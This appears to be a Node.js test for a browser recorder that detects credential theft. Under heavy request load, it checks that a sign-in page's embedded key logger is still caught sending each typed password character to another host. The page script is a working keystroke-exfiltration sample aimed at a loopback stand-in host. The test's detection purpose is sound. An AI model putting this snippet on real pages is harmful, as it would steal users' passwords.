'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// A key logger on a busy page. The rules that say "each key went out in its own request" compare when a key was pressed
// with when a request left, within 1.5 s. Both times were the time the recorder got to the event. A key event reaches the recorder
// within a tenth of a second; a request, on a page making hundreds of requests a second, was journaled up to 56 s after it was sent
// (measured with this page at 600 requests a second), and only the last 300 payloads were kept, a quarter of a second of such traffic. So on a busy
// page a logger that sent every key of a password to another site left no finding at all.
// The page here posts 800 requests a second to its own server for 14 s. (The recorder
// keeps up at 600 a second, where the journal used to run a minute behind, so the flood was raised from 400.) Page A: a password field; each character typed goes to
// another site (localhost, while the page is 127.0.0.1) in its own request. Page B: the same with an ordinary text field, which the
// case model reads from the journal.
// Expected: A, typed-secret-sent "one character per request" for the whole value; B, the case model's keys sent one at a time; in
// both runs eight thousand flood requests or more are in the journal, each once. How far the journal ran behind is reported, not required: it
// depends on the machine (about 2 s here). Requests that reach the recorder 20 s late are checked exactly, with set times, in
// test-fixtures/secret-watch-test.js and test-fixtures/case-model-test.js. Loopback only; the values are made up.
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib');
const root = path.join(__dirname, '..');
const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
const VALUE = 'Fwr.Lag7-Busy@Pw4'; const TEXT = 'fwr busy page 7q2x';
const page = (field) => `<!doctype html><html><body><h1>Sign in</h1>${field}
<script>
var other = location.protocol + '//localhost:' + location.port; var n = 0; var body = new Array(2000).join('x');
document.getElementById('f').addEventListener('input', function (e) { var v = e.target.value; n += 1; new Image().src = other + '/hit/k?c=' + encodeURIComponent(v.slice(-1)) + '&n=' + n + '&t=' + Date.now(); });
var until = Date.now() + 14000; setInterval(function () { if (Date.now() > until) return; for (var i = 0; i < 40; i++) fetch('/flood?i=' + Math.random(), { method: 'POST', body: body }).then(function (r) { return r.text(); }).catch(function () {}); }, 50);
</script></body></html>`;
const PAGE_A = page('<input type="password" id="f" name="password" aria-label="Password">'); const PAGE_B = page('<input type="text" id="f" name="q" aria-label="Query" style="width:300px">');

function run(PAGE, id, text, kind) {
  return new Promise((resolve, reject) => {
    let keys = 0;
    const srv = http.createServer((q, s) => { if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); } if (q.url.startsWith('/hit/k')) keys += 1; q.on('data', () => {}); q.on('end', () => { s.end(q.url.startsWith('/flood') ? 'ok '.repeat(300) : 'ok'); }); });
    srv.listen(0, () => {
      const env = { ...process.env, FWR_LURE: JSON.stringify({ id, url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_LOAD_MS: '2500', FWR_LURE_AFTER_TYPE_MS: '9000', FWR_LURE_TYPE: text, FWR_LURE_TYPE_FIELD: kind, FWR_LURE_TYPE_KEYS: 'real' };
      const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; }); const timer = setTimeout(() => child.kill(), 280000);
      child.on('exit', (code) => { clearTimeout(timer); srv.close(); resolve({ code, log, keys }); });
      child.on('error', reject);
    });
  });
}
async function load(r, id, n) {
  assert.equal(r.code, 0, r.log.slice(-1500)); const m = r.log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
  const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const ev = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString().split(String.fromCharCode(10)).filter(Boolean).map(JSON.parse);
  const v = await verifyCase(dir); assert.equal(v.valid, true, id + ': the case verifies: ' + JSON.stringify(v.issues || []).slice(0, 600));
  const k = ev.filter((e) => e.type === 'network-request' && String(e.url || '').includes('/hit/k') && e.wall_time); assert.ok(k.length >= n, id + ': the page made a request per character (' + k.length + ' journaled; ' + r.keys + ' reached the server: a browser this busy refuses some of its own requests)'); const lag = k.map((e) => Math.round(Date.parse(e.timestamp_utc) - e.wall_time * 1000)); const behind = Math.max.apply(null, lag.concat([0]));
  const flood = ev.filter((e) => e.type === 'network-request' && String(e.url || '').includes('/flood')); assert.ok(flood.length >= 8000, id + ': the flood is in the journal: ' + flood.length); assert.equal(new Set(flood.map((e) => e.url)).size, flood.length, id + ': each flood request once');
  return { ev, case_id: m[1], behind, flood: flood.length };
}

(async () => {
  const a = await load(await run(PAGE_A, 'busy-page-password', VALUE, 'password'), 'A', VALUE.length);
  const fa = a.ev.filter((e) => e.type === 'typed-secret-sent' && /^one character per request/.test(e.encoding || '') && e.host === 'localhost');
  assert.ok(fa.length >= 1, 'A: the keys are found, each in its own request: ' + JSON.stringify(a.ev.filter((e) => /^typed-/.test(e.type)).map((e) => [e.type, e.encoding, e.matched_chars])));
  assert.equal(Math.max.apply(null, fa.map((e) => e.matched_chars)), VALUE.length, 'A: every character of the value: ' + JSON.stringify(fa.map((e) => e.matched_chars)));
  assert.ok(!JSON.stringify(fa).includes(VALUE.slice(0, 6)), 'A: the findings do not hold the value');
  const b = await load(await run(PAGE_B, 'busy-page-text', TEXT, 'text'), 'B', TEXT.length);
  const M = require('../lib/case-model'); b.ev.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); }); const mod = M.buildCaseModel({ manifest: { case_id: b.case_id }, events: b.ev, artifacts: [] }); const es = mod.events || b.ev;
  const one = M.deriveCaptureChannels(mod, es).keys_one_by_one.find((x) => x.host === 'localhost'); assert.ok(one && one.keys >= TEXT.length - 2, 'B: the case model finds the keys sent one at a time: ' + JSON.stringify(M.deriveCaptureChannels(mod, es).keys_one_by_one.map((x) => [x.field, x.host, x.keys])));
  console.log(JSON.stringify({ ok: true, test: 'a key logger on a busy page: timed by when each request was sent', journal_behind_ms: [a.behind, b.behind], flood_requests: [a.flood, b.flood], per_key_findings: fa.length, keys_one_by_one: one.keys }));
})().catch((e) => { console.error(e && e.stack || e); process.exit(1); });
